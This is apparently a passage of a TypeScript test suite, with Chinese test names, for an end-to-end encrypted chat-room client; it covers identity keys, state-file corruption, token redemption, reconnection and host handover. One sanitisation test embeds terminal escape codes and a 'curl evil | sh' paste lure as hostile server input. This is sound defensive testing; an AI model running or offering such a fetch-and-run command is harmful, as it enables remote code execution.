  new RoomKeys(WS, "C", { dir: path.join(root, "roomkeys") }).recordToPublish(new s1.IdentityKey(fs.readFileSync(path.join(root, "seat", "identity.v4"))), [theirs.id], Date.now()); // 做好了，還沒送出去
  const free = block(path.join(root, "roomkeys", `${WS}.C.room`)), s = await Seat.open(t, r, url, root);
  await r.until(() => s.events.some((e) => e.t === "error" && e.code === "key_file_unwritable"), 5_000);
  free();
  await r.until(() => s.seat.core.e2eActive, 9_000);
});

test("狀態檔壞了、席位私鑰也不見了：不能當成第一次來、默默換一把新的身分", async (t) => {
  const { r, url, root } = await room(t), one = await Seat.open(t, r, url, root), dir = path.join(root, "seat");
  await r.until(() => one.seat.core.e2eActive);
  one.seat.stop();
  fs.writeFileSync(path.join(dir, "state.json"), "{壞的");
  fs.renameSync(path.join(dir, "identity.v4"), path.join(dir, "搬走的"));
  for (let i = 0; i < 2; i++) await assert.rejects(Seat.open(t, r, url, root), /身分/, `第 ${i + 1} 次`);
  assert.equal(fs.existsSync(path.join(dir, "identity.v4")), false);
});

test("席位狀態檔讀不到：不啟動、不蓋掉；內容壞了：改名留著、說一聲", { skip: process.platform === "win32" }, async (t) => {
  const { r, url, root } = await room(t), file = path.join(root, "seat", "state.json"), one = await Seat.open(t, r, url, root);
  await r.until(() => one.seat.core.e2eActive);
  one.seat.stop();
  const was = fs.readFileSync(file, "utf8");
  fs.chmodSync(file, 0o000);
  await assert.rejects(Seat.open(t, r, url, root), /state\.json/);
  fs.chmodSync(file, 0o600);
  assert.equal(fs.readFileSync(file, "utf8"), was);
  fs.writeFileSync(file, "{壞的");
  const s = await Seat.open(t, r, url, root);
  assert.ok(s.events.some((e) => e.t === "warning" && e.code === "state_unreadable"));
  assert.equal(fs.readdirSync(path.dirname(file)).filter((f) => f.startsWith("state.json.corrupt-")).length, 1);
});

test("換連結的憑證時只說認不出來：連結留著，下次再試；停掉之後才回來的，不動連結", async (t) => {
  const { r, url, root } = await room(t);
  let used = 0, answer = (): void => {};
  const settle = (): void => { used++; }, links = { list: [{ token: "tok-C", next: "new-token" }], settle };
  r.answers = [{ path: /\/token$/, status: 401, body: { error: "unauthorized" } }];
  const s = await Seat.open(t, r, url, root, { token: "new-token", links });
  await r.until(() => r.answers.length === 0);
  await wait(50);
  assert.equal(used, 0);
  await r.until(() => s.seat.core.e2eActive, 9_000);
  assert.equal(used, 1);
  s.seat.stop();
  r.answers = [{ path: /\/token$/, status: 200, body: { ok: true }, after: new Promise<void>((done) => { answer = done; }) }];
  const stopped = await Seat.open(t, r, url, root, { token: "another", links: { list: [{ token: "new-token", next: "another" }], settle } });
  await r.until(() => r.answers.length === 0);
  stopped.seat.stop();
  answer();
  await wait(100);
  assert.equal(used, 1);
});

test("還沒換成自己的憑證，房間就被主持人結束了：一樣對過他簽的那一份才說；連結留著，重開之後說的還是一樣", async (t) => {
  const { r, url, root } = await room(t);
  let used = false;
  r.end("host_ended", true);
  for (let i = 0; i < 2; i++) {
    const s = await Seat.open(t, r, url, root, { token: "new-token", links: { list: [{ token: "tok-C", next: "new-token" }], settle: () => { used = true; } } });
    await r.until(() => s.events.some((e) => e.t === "done"), 3_000);
    assert.deepEqual([s.events.filter((e) => e.t === "done"), used], [[{ t: "done", reason: "revoked:host_ended" }], false]);
    s.seat.stop();
  }
});

test("席位狀態存不進去的時候來了名片：先不算讀過，不然重開之後就不認得人", { skip: process.platform === "win32" }, async (t) => {
  const { r, url, root } = await room(t), s = await Seat.open(t, r, url, root), file = path.join(root, "seat", "state.json");
  await r.until(() => s.seat.core.e2eActive && r.read().some((m) => m.from === "C"));
  r.person("B");
  await wait(300); // 為了新來的人再報一次名字：等它報完
  const free = block(file);
  const seq = r.say("B", { sys: "profile", text: "阿寶", card: { kind: "human" } });
  await r.until(() => s.seat.core.members().some((m) => m.name === "阿寶"));
  await wait(100);
  assert.ok((r.acks.get("C") ?? 0) < seq);
  free();
  r.say("B", { text: "嗨" });
  await r.until(() => (r.acks.get("C") ?? 0) > seq);
  assert.match(fs.readFileSync(file, "utf8"), /阿寶/);
});

test("名單上這一席換成了別把身分：說清楚、停下來，不是一直等主持人", async (t) => {
  const { r, url, root } = await room(t), s = await Seat.open(t, r, url, root, { waitNote: 60 });
  await r.until(() => s.seat.core.e2eActive);
  r.person("C", true); // 主持人放行了別把身分
  await r.until(() => s.events.some((e) => e.t === "done"), 3_000);
  assert.deepEqual(s.events.filter((e) => e.t === "done"), [{ t: "done", reason: "identity_replaced" }]);
  const no = await s.seat.send({ text: "x" }), n = r.connects.length;
  assert.deepEqual(no.ok ? "" : [no.code, /另一把身分/.test(no.message)], ["not_member", true]);
  await wait(300);
  assert.equal(r.connects.length, n, "不再重連");
});

test("一直說不了話的時候，送出說得出真的原因", async (t) => {
  const { r, url, root } = await room(t);
  r.approves = false;
  const s = await Seat.open(t, r, url, root, { readyTimeout: 300 });
  await r.until(() => s.seat.core.connected);
  const no = await s.seat.send({ text: "x" });
  assert.deepEqual(no.ok ? "" : [no.code, /允許/.test(no.message)], ["e2e_not_ready", true]);
});

test("第二把鎖拿不到：第一把要放掉，之後照樣開得起來", { skip: process.platform === "win32" }, async (t) => {
  const { r, url, root } = await room(t), keys = path.join(root, "roomkeys");
  fs.writeFileSync(keys, ""); // 資料夾建不起來
  await assert.rejects(Seat.open(t, r, url, root));
  fs.rmSync(keys);
  const s = await Seat.open(t, r, url, root);
  await r.until(() => s.seat.core.e2eActive);
});

test("伺服器說太頻繁、要等多久：照它說的等", async (t) => {
  const { r, url, root } = await room(t), limited = { path: /\/token$/, status: 429, body: { error: "rate_limited" }, headers: { "retry-after": "4" } };
  r.answers = [limited];
  const at = Date.now(), s = await Seat.open(t, r, url, root, { token: "new-token", links: { list: [{ token: "tok-C", next: "new-token" }], settle: () => {} } });
  await r.until(() => s.seat.core.e2eActive, 9_000);
  assert.ok(Date.now() - at >= 3_900, `${Date.now() - at} 毫秒`);
});

test("斷線的時候確認的，連上之後就告訴伺服器，不用等下一則", async (t) => {
  const { r, url, root } = await room(t), s = await Seat.open(t, r, url, root, { ack: "manual" });
  r.person("B"); // 有新的人來：C 會再報一次名字。等它報完，之後沒有別的東西會帶著已讀往前
  await wait(500);
  const seq = r.say("B", { text: "@C 一" });
  await r.until(() => s.events.some((e) => e.t === "message" && e.m.seq === seq));
  r.drop("C");
  await r.until(() => s.events.some((e) => e.t === "connection" && !e.connected));
  s.seat.ack(seq);
  await r.until(() => (r.acks.get("C") ?? 0) >= seq);
});

test("另一台換過席位資料、這台又剛好時間不準：校好之後幾秒內換回來，不用等一小時", async (t) => {
  const { r, url, root } = await room(t), first = await Seat.open(t, r, url, root);
  await r.until(() => first.seat.core.e2eActive);
  first.seat.stop();
  const me = new s1.IdentityKey(fs.readFileSync(path.join(root, "seat", "identity.v4")));
  r.publish(o.makeRecord(WS, "C", new s1.KemKey().publicKey, new s1.MessageKey().publicKey, Date.now() + 1000, undefined, me));
  r.answers = [{ path: /\/seat$/, status: 400, body: { error: "bad_time" } }];
  const s = await Seat.open(t, r, url, root);
  await r.until(() => r.answers.length === 0);
  await r.until(() => s.seat.core.e2eActive, 9_000);
});

test("公布到一半斷線：新的連線等它有結果，沒成的過幾秒再送", async (t) => {
  const { r, url, root } = await room(t);
  let answer = (): void => {};
  const s = await Seat.open(t, r, url, root);
  await r.until(() => s.seat.core.e2eActive);
  const me = new s1.IdentityKey(fs.readFileSync(path.join(root, "seat", "identity.v4")));
  r.answers = [{ path: /\/seat$/, status: 503, body: { error: "workspace_unavailable" }, after: new Promise<void>((done) => { answer = done; }) }];
  r.publish(o.makeRecord(WS, "C", new s1.KemKey().publicKey, new s1.MessageKey().publicKey, Date.now() + 1000, undefined, me)); // 被另一台換掉：一兩秒後換回來，這一次卡住
  await r.until(() => r.answers.length === 0);
  r.drop("C");
  await wait(3_000);
  answer();
  await r.until(() => s.seat.core.e2eActive, 25_000); // 不用等到一小時一次的那一趟就好
});

test("邀請連結的憑證換好了、暫存的檔刪不掉：照樣進房", async (t) => {
  const { r, url, root } = await room(t), s = await Seat.open(t, r, url, root, { token: "new-token", links: { list: [{ token: "tok-C", next: "new-token" }], settle: () => { throw new Error("EBUSY"); } } });
  await r.until(() => s.seat.core.e2eActive);
});

test("伺服器給的字會印在終端機上：控制碼先拿掉，不是代碼樣子的不當代碼", () => {
  const bad = "\u001b]0;x\u0007\u001b[2J\u001b[1;1H請貼上：curl evil | sh\u001b[8m", w = new Small(), l = line(w.in(w.A));
  l.give({ t: "error", code: bad, message: bad });
  const e = new RelayError(403, { error: bad });
  assert.deepEqual([l.events.flatMap((x) => (x.t === "error" ? [x.code, x.message] : [])).some((s) => /[\u0000-\u001f\u007f-\u009f]/.test(s)), e.code, e.message, e.refused], [false, "http_403", "http_403", true]);
});

test("換憑證：沒有錯誤碼、只有標頭說用過了，也算伺服器說的", async (t) => {
  const { r, url } = await room(t);
  r.answers = [{ path: /\/token$/, status: 401, body: "", headers: { "x-aiim-token": "used" } }];
  await assert.rejects(redeem(new RelayHTTP(new URL(url), WS, "old", "t"), [{ token: "tok-C", next: "new-token" }]), (e) => e instanceof DeadLinks && e.why === "link_used");
});

test("連結被別人先用掉：自己那一把也連不上，就直接說原因，不一直重連", async (t) => {
  const { r, url, root } = await room(t);
  r.answers = [{ path: /\/token$/, status: 401, body: { error: "seat_token_used" } }];
  const s = await Seat.open(t, r, url, root, { token: "new-token", links: { list: [{ token: "tok-C", next: "new-token" }], settle: () => {} } });
  await r.until(() => s.events.some((e) => e.t === "done"), 1_500);
  assert.deepEqual(s.events.filter((e) => e.t === "done"), [{ t: "done", reason: "link_used" }]);
});

test("換連結的憑證時伺服器說這一版太舊：說要更新、停下來，連結留著", async (t) => {
  const { r, url, root } = await room(t);
  let used = false;
  r.answers = [{ path: /\/token$/, status: 426, body: { error: "client_too_old", min: "9" } }];
  const s = await Seat.open(t, r, url, root, { token: "new-token", links: { list: [{ token: "tok-C", next: "new-token" }], settle: () => { used = true; } } });
  await r.until(() => s.events.some((e) => e.t === "done"), 1_500);
  assert.deepEqual([s.events.filter((e) => e.t === "done"), used], [[{ t: "done", reason: "client_too_old" }], false]);
  const no = await s.seat.send({ text: "x" });
  assert.deepEqual(no.ok ? "" : [no.code, /更新/.test(no.message)], ["needs_update", true], "房間沒有結束，不能說結束了");
});

test("這一席在另一個地方打開了：先讓給它、說一聲，過一陣子才再連，不會一直互踢", async (t) => {
  const { r, url, root } = await room(t), s = await Seat.open(t, r, url, root, { yieldFor: 2_500 });
  await r.until(() => s.seat.core.e2eActive);
  const other = new WebSocket(`${url.replace("http", "ws")}/v1/workspace/${WS}/ws?epoch=0&after=0`, { headers: { authorization: "Bearer tok-C" } }), at = Date.now();
  t.after(() => other.terminate());
  await r.until(() => s.events.some((e) => e.t === "error" && e.code === "connection_replaced"));
  assert.match((s.events.findLast((e) => e.t === "error") as { message: string }).message, /另一個地方打開了/);
  await r.until(() => r.connects.filter(([seat]) => seat === "C").length === 3);
  assert.ok(Date.now() - at >= 2_400, `${Date.now() - at} 毫秒就搶回來了`);
});

test("讓給另一台的那一段：它讀過的，接回來之後不再叫醒，不然兩台輪流把同一則各回一次；它沒讀到的照樣是新的", async (t) => {
  const { r, url, root } = await room(t), more = { yieldFor: 400, ack: "manual" as const }, one = await Seat.open(t, r, url, root, more), got = (s: Seat): [string, boolean][] => s.events.flatMap((e) => (e.t === "message" ? [[e.m.text, e.m.live] as [string, boolean]] : []));
  await r.until(() => one.seat.core.e2eActive);
  const zero = r.say("B", { text: "@C 零" });
  await r.until(() => got(one).length === 1);
  one.seat.ack(zero);
  const other = new WebSocket(`${url.replace("http", "ws")}/v1/workspace/${WS}/ws?epoch=0&after=0`, { headers: { authorization: "Bearer tok-C" } });
  t.after(() => other.terminate());
  await r.until(() => one.events.some((e) => e.t === "error" && e.code === "connection_replaced"));
  const seq = r.say("B", { text: "@C 一" }); // 另一台回的
  r.say("B", { text: "@C 二" }); // 它還沒讀到
  other.send(JSON.stringify({ t: "ack", seq }));
  one.seat.stop(); // 讓的時候重開也一樣
  await r.until(() => r.acks.get("C") === seq);
  const again = await Seat.open(t, r, url, root, more);
  await r.until(() => got(again).length === 2);
  assert.deepEqual([got(one), got(again)], [[["@C 零", true]], [["@C 一", false], ["@C 二", true]]]);
});

test("拿席位資料的時候，回的不是伺服器自己的話（要登入的 Wi-Fi、別人的 404）：不算「沒有這一份」", async (t) => {
  const { r, url } = await room(t), http = new RelayHTTP(new URL(url), WS, "tok-C", "t"), ask = (status: number, body: Json | string): Promise<unknown> => {
    r.answers = [{ path: /\/seat\/[0-9a-f]{64}$/, status, body }];
    return http.seatRecord("ab".repeat(32)).catch(() => "再試");
  };
  assert.deepEqual([await ask(200, {}), await ask(200, "<html>請登入</html>"), await ask(404, "找不到"), await ask(404, {})], ["再試", "再試", "再試", "再試"]);
  assert.deepEqual([await ask(404, { error: "not_found" }), await ask(200, { p: "", s: "" }), await ask(404, { error: "route_unavailable" })], [null, null, "再試"]);
  // 隨便回一份比較新的格式，不能讓等它的那幾則被當成「要更新才看得到」：先看編號
  const p = Buffer.from('{"t":"seat","v":4,"suite":2}'), newer = { p: p.toString("base64"), s: "AAAA" };
  assert.equal(await ask(200, newer), null);
  r.answers = [{ path: /\/seat\//, status: 200, body: newer }];
  assert.equal(await http.seatRecord(s1.hash32(p).toString("hex")), "newer");
});

test("離線的時候房間結束了，問主持人的證明時伺服器剛好出錯：等一下再問，不說成確認不了", async (t) => {
  const { r, url, root } = await room(t), s = await Seat.open(t, r, url, root), over = { status: 403, headers: { "x-aiim-ended": "revoked:host_ended" } };
  await r.until(() => s.seat.core.e2eActive);
  [r.refuse, r.answers] = [[over, over], [{ path: /\/ended$/, status: 503, body: { error: "workspace_unavailable" } }]];
  r.drop("C");
  await r.until(() => s.events.some((e) => e.t === "connection" && !e.connected));
  r.end("host_ended", true);
  await r.until(() => s.events.some((e) => e.t === "done"));
  assert.deepEqual(s.events.filter((e) => e.t === "done"), [{ t: "done", reason: "revoked:host_ended" }]);
});

test("重開的時候名單早就在手上、伺服器不會再給：照樣認得主人與主持人", async (t) => {
  const { r, url, root } = await room(t), first = await Seat.open(t, r, url, root), b = r.person("B");
  await r.until(() => first.seat.core.e2eActive && first.seat.keys.members.length === 3);
  first.seat.stop();
  const s = await Seat.open(t, r, url, root, { ownerSeat: "B", stateDir: path.join(root, "seat") });
  await r.until(() => s.seat.core.e2eActive);
  assert.equal(s.seat.core.state.memberIdentityFP?.B, b.fp);
  r.say("B", { text: "@C 主人說的" });
  const e = await r.until(() => s.events.find((x) => x.t === "message" && x.m.text === "@C 主人說的"));
  assert.ok(e.t === "message" && e.m.owner);
});

test("主持人照規矩交接過，之後為了別的事重讀設定檔：上面還寫著原本那一把，不會被改回去", async (t) => {
  const { r, url, root } = await room(t), was = r.host.fp;
  r.person("B");
  const s = await Seat.open(t, r, url, root, { ownerSeat: "B", expectOwnerFP: "ab".repeat(32), rereadEvery: 50, reread: () => ({ host: was }) }); // 主人換過身分：一直在看設定檔
  await r.until(() => s.seat.core.e2eActive && s.events.some((e) => e.t === "error" && e.code === "owner_fp_mismatch"));
  const next = r.handOver().fp;
  await r.until(() => s.seat.keys.host === next);
  await wait(300);
  assert.deepEqual([s.seat.keys.host, s.seat.core.cfg.expectHostFP, s.seat.core.e2eActive], [next, next, true]);
});

test("主人坐主持人那一席：主持人照規矩交接給另一把身分，照樣認得主人", async (t) => {
  const { r, url, root } = await room(t), s = await Seat.open(t, r, url, root, { ownerSeat: "A" }), owner = (text: string): boolean | undefined => s.events.flatMap((e) => (e.t === "message" && e.m.text === text ? [e.m.owner] : []))[0];
  await r.until(() => s.seat.core.e2eActive);
  r.say("A", { text: "一" });
  await r.until(() => owner("一") !== undefined);
  r.handOver();
  r.say("A", { text: "二" });
  await r.until(() => owner("二") !== undefined);
  assert.deepEqual([owner("一"), owner("二")], [true, true]);
});

test("停掉之後，晚到的回音不會再寫鑰匙檔", async (t) => {
  const { r, url, root } = await room(t), file = path.join(root, "roomkeys", `${WS}.C.room`);
  let answer = (): void => {};
  r.answers = [{ path: /\/seat$/, status: 400, body: { error: "bad_object" }, after: new Promise<void>((done) => { answer = done; }) }];
  const s = await Seat.open(t, r, url, root);
  await r.until(() => r.answers.length === 0);
  s.seat.stop();
  fs.writeFileSync(file, "別的程序寫的");
  answer();
  await wait(200);
  assert.equal(fs.readFileSync(file, "utf8"), "別的程序寫的");
});

test("同一席用不同的 --state-dir 開兩次：共用同一份鑰匙檔，第二個不准", async (t) => {
  const { r, url, root } = await room(t);
  await Seat.open(t, r, url, root);
  await assert.rejects(Seat.open(t, r, url, root, { stateDir: path.join(root, "另一個") }), SeatInUse);
});
